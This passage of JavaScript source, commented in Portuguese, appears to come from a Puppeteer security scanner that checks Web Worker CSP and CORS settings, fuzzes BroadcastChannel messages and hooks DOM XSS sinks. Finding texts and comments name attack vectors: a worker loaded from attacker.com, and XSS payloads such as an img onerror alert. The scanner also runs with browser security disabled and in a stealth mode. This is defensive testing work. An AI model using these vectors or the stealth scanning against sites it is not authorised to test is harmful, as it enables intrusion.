                           'sem sanitização — potencial vetor para DOM XSS ou data exfiltration.',
            echo_data:     appEchoEntry.data,
            sig_confirmed: true,
            evidence:      'BC_MESSAGE_LOG_APP_INSTANCE',
            status:        'ACTIVE',
            exploitable:   true,
            timestamp:     Date.now(),
          });
        } else if (appEchoEntry) {
          // Instância do app recebeu algo após o envio, mas sem a assinatura —
          // listener ativo, dado possivelmente transformado ou filtrado.
          log(`  Eco observado [${payload.name}] — instância do app recebeu (sem assinatura)`, 'yellow', `    ${icons.warning} `);
          this.results.broadcast_channel_findings.push({
            channel_name:  channelName,
            payload_name:  payload.name,
            finding:       'BC-ECHO-OBSERVED',
            severity:      'LOW',
            id:            'CWE-346',
            echo_data:     appEchoEntry.data,
            sig_confirmed: false,
            evidence:      'BC_MESSAGE_LOG_APP_INSTANCE',
            status:        'LATENT',
            timestamp:     Date.now(),
          });
        } else {
          log(`  Sem eco no log do app [${payload.name}]`, 'green', `    ${icons.safe} `);
        }
      }

      // Extrai campos de ecos confirmados para enriquecer o contexto de taint_fields.
      // Usa apenas entradas com evidência real (BC_MESSAGE_LOG_APP_INSTANCE).
      const echoFields = this.results.broadcast_channel_findings
        .filter(f => f.channel_name === channelName &&
                     f.evidence === 'BC_MESSAGE_LOG_APP_INSTANCE' &&
                     f.echo_data && typeof f.echo_data === 'object' &&
                     !Array.isArray(f.echo_data))
        .flatMap(f => Object.keys(f.echo_data));

      if (echoFields.length > 0) {
        const newFields = echoFields.filter(f => !this.results.taint_fields.includes(f));
        if (newFields.length > 0) {
          this.results.taint_fields = [...this.results.taint_fields, ...newFields];
          log(`  Campos de eco adicionados ao contexto de taint: ${newFields.join(', ')}`, 'dim', `    ${icons.dna} `);
        }
      }

      console.log('');
    }

    // ── Sumário ───────────────────────────────────────────────────────────────
    const confirmed = this.results.broadcast_channel_findings.filter(f => f.sig_confirmed).length;
    const errors    = this.results.broadcast_channel_findings.filter(f => f.finding === 'BC-POST-ERROR').length;
    log(`BC Fuzzing concluído: ${bcMeta.length} canal(is) | ${confirmed} eco(s) confirmado(s) | ${errors} erro(s)`,
        confirmed > 0 ? 'red' : 'cyan', `  ${icons.stats} `);
    log(`Confirmação DOM XSS via sink hooks: ver dom_xss_findings`, 'dim', `  ${icons.info} `);
    console.log('');
  }

  sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
  }

  progressBar(current, total, label) {
    const percentage = Math.round((current / total) * 100);
    const filled = Math.round(percentage / 2);
    const empty = 50 - filled;
    const bar = '█'.repeat(filled) + '░'.repeat(empty);
    process.stdout.write(`\r${colors.cyan}${label}${colors.reset} [${bar}] ${percentage}%`);
    if (current === total) console.log('');
  }

  // ============================================================================
  // SESSION INJECTION (cookies / localStorage / Bearer token)
  // ============================================================================
  async _injectSession(page) {
    const authModes = [];

    // ── Cookies ───────────────────────────────────────────────────────────────
    if (this.options.cookies) {
      let cookieList = this.options.cookies;

      // Aceita caminho para arquivo JSON ou array direto
      if (typeof cookieList === 'string') {
        try {
          cookieList = JSON.parse(readFileSync(cookieList, 'utf8'));
        } catch (e) {
          log(`Erro ao carregar cookies de "${cookieList}": ${e.message}`, 'red', `${icons.cross} `);
          cookieList = [];
        }
      }

      if (Array.isArray(cookieList) && cookieList.length > 0) {
        // Garante que cada cookie tem domain; usa domínio do alvo como fallback
        const targetDomain = new URL(this.url).hostname;
        const normalized = cookieList.map(c => ({
          domain: targetDomain,
          path:   '/',
          ...c
        }));
        await page.setCookie(...normalized);
        log(`Cookies injetados: ${normalized.length} entradas`, 'green', `${icons.check} `);
        authModes.push('cookies');
      }
    }

    // ── localStorage ─────────────────────────────────────────────────────────
    if (this.options.localStorageData) {
      let lsData = this.options.localStorageData;

      if (typeof lsData === 'string') {
        try {
          lsData = JSON.parse(readFileSync(lsData, 'utf8'));
        } catch (e) {
          log(`Erro ao carregar localStorage de "${lsData}": ${e.message}`, 'red', `${icons.cross} `);
          lsData = null;
        }
      }

      if (lsData && typeof lsData === 'object') {
        // localStorage só pode ser escrito após navegação para a origem alvo.
        // Navega para about:blank primeiro e depois sobrescreve via evaluateOnNewDocument
        // para garantir que os dados estejam presentes antes da primeira execução de JS.
        await page.evaluateOnNewDocument((data) => {
          for (const [key, value] of Object.entries(data)) {
            localStorage.setItem(key, typeof value === 'string' ? value : JSON.stringify(value));
          }
        }, lsData);
        log(`localStorage preparado: ${Object.keys(lsData).length} chave(s)`, 'green', `${icons.check} `);
        authModes.push('localStorage');
      }
    }

    // ── Bearer Token (Authorization header) ──────────────────────────────────
    if (this.options.authHeader) {
      // Cabeçalho é injetado via request interception em phase1 (ver listener de request).
      // Registra aqui apenas para feedback e metadata.
      const preview = this.options.authHeader.length > 30
        ? this.options.authHeader.substring(0, 30) + '…'
        : this.options.authHeader;
      log(`Authorization header configurado: ${preview}`, 'green', `${icons.check} `);
      authModes.push('bearer');
    }

    if (authModes.length === 0) {
      log('Sem sessão autenticada (modo anônimo)', 'dim', `${icons.info} `);
      this.results.scan_metadata.auth_mode = 'none';
    } else {
      this.results.scan_metadata.auth_mode = authModes.join('+');
      log(`Modo de autenticação: ${this.results.scan_metadata.auth_mode}`, 'cyan', `${icons.shield} `);
    }
  }

  // ============================================================================
  // CSP ANALYZER
  // Extrai e avalia Content-Security-Policy de duas fontes independentes:
  //   A) Header HTTP — lido da resposta do Puppeteer (page.goto response)
  //   B) Meta tag    — extraída do DOM via page.evaluate após navegação completa
  //
  // Merge aditivo (CSP Level 3 §7.1):
  //   Quando múltiplas políticas coexistem (header + meta), um recurso só é
  //   permitido se PASSAR em TODAS elas. Portanto a política efetiva é a
  //   INTERSEÇÃO — a mais restritiva de cada token.
  //   Um finding só é marcado exploitable:true se TODAS as políticas permitirem
  //   o vetor, não apenas uma delas.
  //
  // Ordem de precedência de diretivas (per spec):
  //   worker-src → child-src → script-src → default-src
  //
  // Tokens analisados:
  //   '*' / 'http:' / 'https:'  → qualquer origem (HIGH)
  //   'unsafe-eval'              → eval/new Function no worker (HIGH)
  //   'unsafe-inline'            → blob workers inline (MEDIUM)
  //   ausência de 'blob:'        → possível blob worker não bloqueado (LOW)
  //   ausência de CSP            → sem proteção alguma (HIGH)
  //   'none'                     → política mais restritiva possível (info)
  // ============================================================================
  _parseCspDirective(policyString) {
    // Retorna null se a string estiver vazia
    if (!policyString || !policyString.trim()) return null;

    // Divide a policy em diretivas (separadas por ;)
    const directives = {};
    policyString.split(';').forEach(part => {
      const trimmed = part.trim();
      if (!trimmed) return;
      const tokens = trimmed.split(/\s+/);
      const name   = tokens[0].toLowerCase();
      directives[name] = tokens.slice(1).map(t => t.toLowerCase());
    });

    // Resolve a diretiva efetiva seguindo a ordem de precedência
    // worker-src → child-src → script-src → default-src
    let effectiveName = null;
    let effectiveTokens = null;

    for (const candidate of ['worker-src', 'child-src', 'script-src', 'default-src']) {
      if (directives[candidate] !== undefined) {
        effectiveName   = candidate;
        effectiveTokens = directives[candidate];
        break;
      }
    }

    return { directives, effectiveName, effectiveTokens };
  }

  /**
   * Avalia a política CSP efetiva já resolvida (merge aditivo de N políticas).
   * Retorna array de findings CSP.
   *
   * @param {Array<{source, effectiveName, effectiveTokens}>} resolvedPolicies
   *   Cada elemento representa uma policy ativa (HTTP header ou meta tag).
   * @param {string} targetUrl
   */
  _evaluateCspPolicies(resolvedPolicies, targetUrl) {
    const findings = [];

    // ── Caso 0: sem nenhuma política CSP ──────────────────────────────────────
    if (resolvedPolicies.length === 0) {
      findings.push({
        id:          'CWE-693',
        title:       'Content-Security-Policy ausente — sem proteção contra Worker injection',
        severity:    'HIGH',
        cvss:        7.5,
        cwe:         'CWE-693',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: 'A página não define nenhuma política Content-Security-Policy via header HTTP ' +
                     'nem via <meta http-equiv>. Sem worker-src, child-src ou script-src, o browser ' +
                     'permite que qualquer script instancie Workers de qualquer origem.',
        impact:      'Atacante com XSS pode instanciar Workers arbitrários de qualquer domínio, ' +
                     'inclusive blob Workers com código inline, sem qualquer bloqueio do browser.',
        status:      'ACTIVE',
        exploitable: true,
        source:      'absence',
        analysis_type: 'CSP',
      });
      return findings;
    }

    // ── Merge aditivo: coleta todos os tokens de TODAS as políticas ───────────
    // Para cada vetor de ataque, verifica se TODAS as políticas o permitem.
    // Se ao menos uma política bloquear, o vetor não é exploitável nesse contexto.

    // Helper: verifica se um conjunto de tokens permite um determinado valor
    const policyAllows = (tokens, value) => {
      if (!tokens || tokens.length === 0) return true; // ausência = sem restrição
      if (tokens.includes("'none'")) return false;
      return tokens.some(t => t === value || t === '*' || t === 'http:' || t === 'https:');
    };

    const allPoliciesAllow = (checkFn) =>
      resolvedPolicies.every(p => p.effectiveTokens ? checkFn(p.effectiveTokens) : true);

    // ── Vetor 1: Worker de origem arbitrária (*) ──────────────────────────────
    const wildcardAllowed = allPoliciesAllow(tokens =>
      tokens.some(t => t === '*' || t === 'http:' || t === 'https:')
    );

    if (wildcardAllowed) {
      const sources = resolvedPolicies
        .map(p => `${p.source} → ${p.effectiveName}: ${(p.effectiveTokens || []).join(' ')}`)
        .join(' | ');
      findings.push({
        id:          'CWE-693',
        title:       'worker-src permissivo — Workers de qualquer origem permitidos',
        severity:    'HIGH',
        cvss:        7.5,
        cwe:         'CWE-693',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: `A diretiva efetiva para Workers permite carregamento de scripts de qualquer ` +
                     `origem. Todas as políticas ativas concordam: ${sources}`,
        impact:      'Atacante com XSS pode forçar new Worker("https://attacker.com/malicious.js") ' +
                     'sem bloqueio do browser.',
        status:      'ACTIVE',
        exploitable: true,
        effective_policies: resolvedPolicies.map(p => ({
          source: p.source,
          directive: p.effectiveName,
          tokens: p.effectiveTokens,
        })),
        analysis_type: 'CSP',
        legacy_note:   'worker-src foi introduzido no CSP Level 3. Browsers legados ignoram essa ' +
                       'diretiva e usam script-src ou default-src — uma policy com worker-src none ' +
                       'mas script-src * é efetivamente permissiva em browsers antigos.',
      });
    }

    // ── Vetor 2: unsafe-eval — permite eval/new Function no Worker ────────────
    const unsafeEvalAllowed = allPoliciesAllow(tokens =>
      tokens.includes("'unsafe-eval'")
    );

    if (unsafeEvalAllowed) {
      findings.push({
        id:          'CWE-693',
        title:       "worker-src 'unsafe-eval' — eval() e new Function() permitidos no Worker",
        severity:    'HIGH',
        cvss:        7.5,
        cwe:         'CWE-693',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: "A diretiva CSP efetiva inclui 'unsafe-eval', permitindo que código executado " +
                     "dentro de Workers use eval() e new Function(). Isso anula a proteção que o " +
                     "CSP oferece contra code injection via essas APIs.",
        impact:      'Achados de eval/new Function nos Workers desta aplicação são exploitáveis ' +
                     'mesmo com CSP presente.',
        status:      'ACTIVE',
        exploitable: true,
        effective_policies: resolvedPolicies.map(p => ({ source: p.source, directive: p.effectiveName, tokens: p.effectiveTokens })),
        analysis_type: 'CSP',
      });
    }

    // ── Vetor 3: unsafe-inline — permite blob Workers ─────────────────────────
    const unsafeInlineAllowed = allPoliciesAllow(tokens =>
      tokens.includes("'unsafe-inline'")
    );

    if (unsafeInlineAllowed) {
      findings.push({
        id:          'CWE-693',
        title:       "worker-src 'unsafe-inline' — blob Workers inline permitidos",
        severity:    'MEDIUM',
        cvss:        5.3,
        cwe:         'CWE-693',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: "A diretiva CSP efetiva inclui 'unsafe-inline'. Embora 'unsafe-inline' " +
                     "não afete diretamente new Worker(), indica política permissiva que pode " +
                     "combinar com blob: para permitir Workers inline.",
        impact:      'Blob Workers criados via new Worker(blobUrl) podem não ser bloqueados.',
        status:      'LATENT',
        exploitable: false,
        effective_policies: resolvedPolicies.map(p => ({ source: p.source, directive: p.effectiveName, tokens: p.effectiveTokens })),
        analysis_type: 'CSP',
      });
    }

    // ── Vetor 4: blob: não explicitamente bloqueado em políticas restritivas ──
    // Só relevante quando a policy tenta ser restritiva (não-wildcard, não-ausente)
    // mas não lista explicitamente 'blob:' como proibido ou permitido.
    // Nota: na ausência de 'blob:' numa policy restritiva, o comportamento
    // depende do browser — alguns bloqueiam por default, outros não.
    const hasRestrictivePolicy = resolvedPolicies.some(p =>
      p.effectiveTokens &&
      !p.effectiveTokens.some(t => t === '*' || t === 'http:' || t === 'https:') &&
      !p.effectiveTokens.includes("'none'")
    );

    const blobExplicitlyHandled = resolvedPolicies.every(p =>
      !p.effectiveTokens ||
      p.effectiveTokens.includes('blob:') ||
      p.effectiveTokens.includes("'none'") ||
      p.effectiveTokens.some(t => t === '*')
    );

    if (hasRestrictivePolicy && !blobExplicitlyHandled) {
      findings.push({
        id:          'CWE-693',
        title:       "worker-src não menciona blob: — Blob Workers podem não ser bloqueados",
        severity:    'LOW',
        cvss:        3.1,
        cwe:         'CWE-693',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: 'A política CSP efetiva para Workers não inclui nem "blob:" nem "none" ' +
                     'explicitamente. O tratamento de blob: em workers varia entre browsers: ' +
                     'alguns o bloqueiam implicitamente, outros não.',
        impact:      'Em browsers que não bloqueiam blob: por default, Blob Workers ' +
                     '(new Worker(URL.createObjectURL(...))) podem ser criados mesmo com CSP restritivo.',
        status:      'LATENT',
        exploitable: false,
        effective_policies: resolvedPolicies.map(p => ({ source: p.source, directive: p.effectiveName, tokens: p.effectiveTokens })),
        analysis_type: 'CSP',
      });
    }

    // ── Info: política 'none' — mais restritiva possível ─────────────────────
    const allNone = resolvedPolicies.length > 0 && resolvedPolicies.every(p =>
      p.effectiveTokens?.includes("'none'")
    );

    if (allNone) {
      findings.push({
        id:          'INFO-CSP-NONE',
        title:       "worker-src 'none' — Workers completamente bloqueados pelo CSP",
        severity:    'INFO',
        cvss:        0,
        cwe:         'N/A',
        description: "Todas as políticas CSP ativas definem 'none' para a diretiva efetiva de Workers. " +
                     "O browser bloqueará qualquer tentativa de instanciar um Worker nesta origem.",
        impact:      'Positivo — Workers externos bloqueados. Blob Workers também bloqueados.',
        status:      'INFO',
        exploitable: false,
        analysis_type: 'CSP',
      });
    }

    return findings;
  }

  /**
   * Ponto de entrada da análise de CSP.
   * Chamado logo após page.goto() na Phase 1.
   * Lê CSP de duas fontes e faz o merge aditivo.
   */
  async analyzeCsp(page, httpResponse) {
    log('─'.repeat(80), 'cyan');
    log('CSP ANALYSIS — worker-src / child-src / script-src', 'bright', `${icons.shield} `);
    log('─'.repeat(80), 'cyan');

    const rawPolicies = [];

    // ── Fonte A: header HTTP (case-insensitive via objeto plain do Puppeteer) ──
    // page.goto() retorna a Response — headers já normalizados para lowercase.
    try {
      const headers = httpResponse?.headers() || {};
      const cspHeader = headers['content-security-policy'];
      if (cspHeader) {
        rawPolicies.push({ source: 'HTTP-Header', raw: cspHeader });
        log(`  CSP via HTTP header detectado`, 'cyan', `  ${icons.check} `);
      } else {
        log(`  Sem CSP no HTTP header`, 'dim', `  ${icons.info} `);
      }
    } catch (e) {
      log(`  Erro ao ler headers HTTP: ${e.message}`, 'dim', `  ${icons.warning} `);
    }

    // ── Fonte B: meta tag no DOM ──────────────────────────────────────────────
    // page.evaluate após networkidle2 — DOM completamente processado.
    // Múltiplas meta tags são possíveis (embora incomum) — coletamos todas.
    try {
      const metaPolicies = await page.evaluate(() => {
        const metas = Array.from(
          document.querySelectorAll('meta[http-equiv="Content-Security-Policy" i]')
        );
        return metas.map(m => m.getAttribute('content')).filter(Boolean);
      });

      for (const metaRaw of metaPolicies) {
        rawPolicies.push({ source: 'Meta-Tag', raw: metaRaw });
        log(`  CSP via <meta> detectado`, 'cyan', `  ${icons.check} `);
      }

      if (metaPolicies.length === 0) {
        log(`  Sem CSP em <meta> tags`, 'dim', `  ${icons.info} `);
      }
    } catch (e) {
      log(`  Erro ao ler meta tags: ${e.message}`, 'dim', `  ${icons.warning} `);
    }

    // ── Parse e resolve cada política ────────────────────────────────────────
    const resolvedPolicies = rawPolicies.map(p => {
      const parsed = this._parseCspDirective(p.raw);
      return {
        source:          p.source,
        raw:             p.raw,
        effectiveName:   parsed?.effectiveName   ?? null,
        effectiveTokens: parsed?.effectiveTokens ?? null,
        allDirectives:   parsed?.directives      ?? {},
      };
    });

    // Log da resolução por política
    for (const rp of resolvedPolicies) {
      if (rp.effectiveName) {
        log(`  [${rp.source}] diretiva efetiva: ${rp.effectiveName} → ${(rp.effectiveTokens || []).join(' ')}`,
            'cyan', `    ${icons.arrow} `);
      } else {
        log(`  [${rp.source}] nenhuma diretiva de Worker encontrada (sem worker-src/child-src/script-src/default-src)`,
            'yellow', `    ${icons.warning} `);
      }
    }

    // ── Avalia e gera findings ────────────────────────────────────────────────
    const cspFindings = this._evaluateCspPolicies(resolvedPolicies, this.url);

    // Armazena análise completa nos resultados
    this.results.csp_analysis = {
      raw_policies:       rawPolicies,
      resolved_policies:  resolvedPolicies,
      total_policies:     rawPolicies.length,
      findings:           cspFindings,
    };

    // Eleva findings para o pipeline unificado de vulnerabilidades
    for (const f of cspFindings) {
      if (f.severity === 'HIGH' || f.severity === 'MEDIUM') {
        this.results.vulnerabilities.active.push({ ...f, source_file: this.url, line: 0 });
        log(`  [${f.severity}] ${f.title}`, f.severity === 'HIGH' ? 'red' : 'yellow', `  ${icons.vuln} `);
      } else if (f.severity === 'LOW') {
        this.results.vulnerabilities.latent.push({ ...f, source_file: this.url, line: 0 });
        log(`  [LOW] ${f.title}`, 'dim', `  ${icons.info} `);
      } else if (f.severity === 'INFO') {
        log(`  [INFO] ${f.title}`, 'green', `  ${icons.safe} `);
      }
    }

    if (cspFindings.length === 0) {
      log('  CSP configurado corretamente para Workers', 'green', `  ${icons.safe} `);
    }

    console.log('');
  }

  // ============================================================================
  // CORS ANALYZER
  // Inspeciona cabeçalhos CORS nos fetches existentes de scripts de workers.
  // Não faz requisições adicionais — lê headers do objeto Response já obtido.
  //
  // Casos analisados:
  //   1. ACAO: * + ACAC: true → misconfiguration crítica (browser bloqueará,
  //      mas indica servidor mal configurado; impacto: DoS da funcionalidade)
  //   2. ACAO: * → wildcard (qualquer origem pode carregar o script cross-origin)
  //   3. ACAO: null → permite carregamento de contextos sandboxed (iframe sandbox,
  //      file://) — vetor de exfiltração em contextos específicos
  //   4. ACAO dinâmico sem Vary: Origin → cache poisoning de CORS
  //   5. ACAC: true com ACAO específico → credenciais enviadas cross-origin
  //
  // Nota sobre case-insensitivity:
  //   res.headers.get() usa o objeto Headers da Fetch API, que normaliza nomes
  //   de cabeçalhos para lowercase internamente — safe against case variation.
  // ============================================================================
  analyzeCorsHeaders(res, scriptUrl, scriptType) {
    const findings = [];

    // res.headers.get() — case-insensitive por spec da Fetch API
    const acao = res.headers.get('access-control-allow-origin');
    const acac = res.headers.get('access-control-allow-credentials');
    const vary = res.headers.get('vary');

    // Sem nenhum header CORS — script same-origin ou CORS não configurado
    if (!acao) return findings;

    const isWildcard     = acao.trim() === '*';
    const isNull         = acao.trim() === 'null';
    const credentialsTrue = acac?.trim().toLowerCase() === 'true';

    // ── Caso 1: ACAO: * + ACAC: true — combinação inválida por spec ──────────
    // O browser bloqueará o carregamento em modo credenciado (Fetch spec §3.2.5).
    // Impacto primário: DoS da funcionalidade do Worker para usuários autenticados.
    // Impacto secundário: indica servidor mal configurado (possível exploração parcial).
    if (isWildcard && credentialsTrue) {
      findings.push({
        id:          'CWE-942',
        title:       `[CORS] ACAO: * + ACAC: true — misconfiguration crítica em ${basename(scriptUrl)}`,
        severity:    'HIGH',
        cvss:        7.5,
        cwe:         'CWE-942',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: `O script de Worker "${basename(scriptUrl)}" responde com ` +
                     `Access-Control-Allow-Origin: * e Access-Control-Allow-Credentials: true ` +
                     `simultaneamente. Esta combinação é inválida pela Fetch spec (§3.2.5) — ` +
                     `browsers modernos rejeitarão o carregamento em requisições credenciadas.`,
        impact:      'DoS da funcionalidade do Worker para usuários autenticados. Indica ' +
                     'servidor mal configurado que pode ter outros vetores CORS exploitáveis.',
        status:      'ACTIVE',
        exploitable: false,
        browser_behavior: 'BLOCKED — browser rejects ACAO:* with ACAC:true per Fetch spec',
        script_url:  scriptUrl,
        script_type: scriptType,
        headers:     { 'access-control-allow-origin': acao, 'access-control-allow-credentials': acac },
        analysis_type: 'CORS',
      });
      return findings; // Sem análise adicional — erro já reportado
    }

    // ── Caso 2: ACAO: * (wildcard sem credentials) ────────────────────────────
    if (isWildcard) {
      findings.push({
        id:          'CWE-942',
        title:       `[CORS] ACAO: * — script de Worker acessível por qualquer origem`,
        severity:    'MEDIUM',
        cvss:        5.3,
        cwe:         'CWE-942',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: `O script de Worker "${basename(scriptUrl)}" retorna ` +
                     `Access-Control-Allow-Origin: *. Qualquer origem pode carregar este script ` +
                     `cross-origin, incluindo sites de terceiros ou páginas de atacante.`,
        impact:      'Qualquer site pode instanciar este Worker ou importar seu código. ' +
                     'Se o script contiver lógica sensível ou referências a dados internos, ' +
                     'esses podem ser exfiltrados.',
        status:      'ACTIVE',
        exploitable: true,
        script_url:  scriptUrl,
        script_type: scriptType,
        headers:     { 'access-control-allow-origin': acao },
        analysis_type: 'CORS',
      });
    }

    // ── Caso 3: ACAO: null ────────────────────────────────────────────────────
    if (isNull) {
      findings.push({
        id:          'CWE-942',
        title:       `[CORS] ACAO: null — script de Worker acessível por contextos sandboxed`,
        severity:    'MEDIUM',
        cvss:        5.8,
        cwe:         'CWE-942',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: `O script de Worker "${basename(scriptUrl)}" retorna ` +
                     `Access-Control-Allow-Origin: null. Iframes com atributo sandbox e páginas ` +
                     `carregadas via file:// têm origin "null" — esse header os autoriza a ` +
                     `carregar e executar este script.`,
        impact:      'Iframe sandboxed em qualquer site pode carregar e executar este Worker, ' +
                     'potencialmente exfiltrando dados do script ou usando-o como pivot.',
        status:      'ACTIVE',
        exploitable: true,
        script_url:  scriptUrl,
        script_type: scriptType,
        headers:     { 'access-control-allow-origin': acao },
        analysis_type: 'CORS',
      });
    }

    // ── Caso 4: ACAO dinâmico sem Vary: Origin → cache poisoning de CORS ──────
    // ACAO não-wildcard e não-null significa que é um valor específico (refletido ou fixo).
    // Se o servidor reflete a Origin do request sem Vary: Origin, respostas cacheadas
    // podem ser entregues com ACAO errado para outras origens.
    if (!isWildcard && !isNull && vary) {
      const varyTokens = vary.toLowerCase().split(',').map(v => v.trim());
      if (!varyTokens.includes('origin')) {
        findings.push({
          id:          'CWE-346',
          title:       `[CORS] ACAO dinâmico sem Vary: Origin — possível cache poisoning de CORS`,
          severity:    'MEDIUM',
          cvss:        5.0,
          cwe:         'CWE-346',
          owasp:       'A05:2021 – Security Misconfiguration',
          description: `O script de Worker "${basename(scriptUrl)}" retorna um valor de ` +
                       `Access-Control-Allow-Origin específico (${acao}) mas não inclui ` +
                       `"Origin" no header Vary. Se a resposta for cacheada por um proxy ou CDN, ` +
                       `a versão com ACAO de uma origem pode ser entregue a requests de outra origem.`,
          impact:      'Cache poisoning de CORS: resposta autorizada para origin A pode ser ' +
                       'servida para origin B, permitindo ou bloqueando acesso incorretamente.',
          status:      'LATENT',
          exploitable: false,
          script_url:  scriptUrl,
          script_type: scriptType,
          headers:     { 'access-control-allow-origin': acao, 'vary': vary },
          analysis_type: 'CORS',
        });
      }
    }

    // ── Caso 5: ACAC: true com ACAO específico — credenciais cross-origin ─────
    if (!isWildcard && !isNull && credentialsTrue) {
      findings.push({
        id:          'CWE-942',
        title:       `[CORS] ACAC: true — Worker script carregável com credenciais cross-origin`,
        severity:    'MEDIUM',
        cvss:        5.8,
        cwe:         'CWE-942',
        owasp:       'A05:2021 – Security Misconfiguration',
        description: `O script de Worker "${basename(scriptUrl)}" permite carregamento ` +
                     `credenciado (Access-Control-Allow-Credentials: true) com origem específica ` +
                     `(${acao}). Requisições cross-origin incluirão cookies e headers de autenticação.`,
        impact:      'Se o ACAO for configurado para refletir a Origin do request sem validação, ' +
                     'qualquer origem pode carregar o script com credenciais do usuário.',
        status:      'LATENT',
        exploitable: false,
        script_url:  scriptUrl,
        script_type: scriptType,
        headers:     { 'access-control-allow-origin': acao, 'access-control-allow-credentials': acac },
        analysis_type: 'CORS',
      });
    }

    return findings;
  }

  // ============================================================================
  // PHASE 1: DETECTION (Runtime)
  // ============================================================================
  async phase1_detection() {
    log('═'.repeat(80), 'cyan');
    log('PHASE 1: WORKER DETECTION (Runtime)', 'bright', `${icons.scan} `);
    log('═'.repeat(80), 'cyan');
    console.log('');

    log(`Target: ${this.url}`, 'white', `${icons.target} `);

    // ── Stealth mode ──────────────────────────────────────────────────────────
    const useStealthMode = this.options.stealth && stealthAvailable;
    if (useStealthMode) {
      log('Stealth mode ATIVO (puppeteer-extra-plugin-stealth)', 'green', `${icons.ghost} `);
      this.results.scan_metadata.stealth_active = true;
    } else if (this.options.stealth && !stealthAvailable) {
      log('Stealth mode solicitado mas puppeteer-extra NÃO instalado. Usando puppeteer padrão.', 'yellow', `${icons.warning} `);
      log('  → npm install puppeteer-extra puppeteer-extra-plugin-stealth', 'dim');
    } else {
      log('Stealth mode desativado (--no-stealth)', 'dim', `${icons.info} `);
    }

    log(`Launching browser...`, 'blue', `${icons.rocket} `);

    const browser = await puppeteer.launch({
      headless: this.options.headless ? "new" : false,
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
        '--disable-web-security',
        '--disable-features=IsolateOrigins,site-per-process'
      ]
    });

    // [FIX] browser sempre fechado, mesmo em falha
    try {
      const page = await browser.newPage();

      // ── Injeção de sessão autenticada ───────────────────────────────────────
      await this._injectSession(page);

      await page.setRequestInterception(true);

      let requestCount = 0;
      page.on('request', request => {
        const url  = request.url();
        const type = request.resourceType();
        requestCount++;
        if (type === 'script') {
          this.results.sources.push({
            url, type: 'script', method: request.method(), headers: request.headers()
          });
          if (this.options.verbose) log(`Script: ${basename(url)}`, 'dim', `  ${icons.file} `);
        }

        // [NEW] injetar Authorization header em todas as requisições quando authHeader fornecido
        if (this.options.authHeader) {
          const headers = { ...request.headers(), 'Authorization': this.options.authHeader };
          request.continue({ headers });
        } else {
          request.continue();
        }
      });

      page.on('console', msg => {
        const text = msg.text();

        if (text.includes('[WORKER]')) {
          log(text, 'blue', `${icons.info} `);
        }

        // Fix A: captura hits de DOM XSS em tempo real no processo Node.js.
        // O listener roda fora do contexto da aba — sobrevive a qualquer
        // navegação, reload ou crash da página.
        if (text.startsWith('[BW_XSS_HIT] ')) {
          try {
            const hit = JSON.parse(text.slice('[BW_XSS_HIT] '.length));

            // Só registra como finding confirmado se a assinatura do fuzzer
            // foi encontrada no valor — não todo innerHTML é vulnerabilidade.
            const isConfirmed = hit.sig_found === true;

            const finding = {
              id:           'DOM-XSS',
              title:        `DOM XSS via worker→page flow — sink: ${hit.sink}`,
              severity:     isConfirmed ? 'CRITICAL' : 'MEDIUM',
              cvss:         isConfirmed ? 9.3 : 5.5,
              cwe:          'CWE-79',
              owasp:        'A03:2021 – Injection',
              sink:         hit.sink,
              value_preview: hit.value_preview,
              sig_confirmed: isConfirmed,
              timestamp:    hit.timestamp,
              status:       isConfirmed ? 'DOM-XSS-CONFIRMED' : 'DOM-SINK-OBSERVED',
              impact:       isConfirmed
                ? 'Dado controlável pelo atacante via postMessage chega a sink de DOM — XSS confirmado em tempo real'
                : 'Sink de DOM ativo detectado — requer análise manual para confirmar exploitabilidade',
              exploitable:  isConfirmed,
              limitations:  'same-origin only; frameworks (React/Vue/Angular) podem não ser cobertos; shadow DOM excluído',
              extra:        hit.extra || {},
            };

            this.results.dom_xss_findings.push(finding);

            if (isConfirmed) {
              this.results.vulnerabilities.critical.push(finding);
              log(`DOM XSS CONFIRMADO: ${hit.sink} contém assinatura do fuzzer`, 'red', `${icons.bomb} `);
              log(`  Preview: ${hit.value_preview?.substring(0, 80)}`, 'dim', `    ${icons.arrow} `);
            } else {
              this.results.vulnerabilities.active.push({ ...finding, severity: 'MEDIUM' });
              log(`Sink de DOM observado: ${hit.sink}`, 'yellow', `${icons.warning} `);
            }
          } catch {
            // JSON malformado — ignora silenciosamente
          }
        }
      });

      // ── Dialog handler — previne travamento por alert/confirm/prompt ──────────
      // alert() é síncrono e modal no Chromium: enquanto a caixa está aberta, todo
      // JavaScript da aba — incluindo o setTimeout do fuzzer — fica pausado
      // indefinidamente. Payloads como '<img src=x onerror=alert(1)>' ou
      // 'javascript:alert(1)' disparam isso em aplicações vulneráveis.
      // dialog.dismiss() fecha o diálogo imediatamente sem interação do usuário,
      // permitindo que o event loop retome e o scan continue normalmente.
      // O tipo e a mensagem são logados para que o operador saiba que um XSS
      // real chegou a ponto de executar código — evidência adicional de exploração.
      page.on('dialog', async (dialog) => {
        const type = dialog.type();    // 'alert' | 'confirm' | 'prompt' | 'beforeunload'
        const msg  = dialog.message();
        log(`Diálogo interceptado [${type}]: "${msg.substring(0, 80)}" — descartando automaticamente`, 'yellow', `${icons.warning} `);
        try { await dialog.dismiss(); } catch { /* já fechado — ignora */ }
      });

      // Hook nos construtores do navegador
      await page.evaluateOnNewDocument(() => {
        const OriginalWorker       = window.Worker;
        const OriginalSharedWorker = window.SharedWorker;  // [NEW]
        const OriginalBlob         = window.Blob;
        const OriginalURL          = window.URL;
        const OriginalMessageChannel   = window.MessageChannel;    // [NEW]
        const OriginalBroadcastChannel = window.BroadcastChannel;  // [NEW]

        const workers        = [];
        const blobContents   = new Map();

        window.__ACTIVE_WORKER_INSTANCES__ = [];
        window.__SHARED_WORKERS__          = [];  // [FIX] inicializado aqui, não só na leitura
        window.__MESSAGE_CHANNELS__        = [];  // [NEW]
        window.__BROADCAST_CHANNELS__      = [];  // [NEW]

        // ── Blob hook ──────────────────────────────────────────────────────────
        window.Blob = function(...args) {
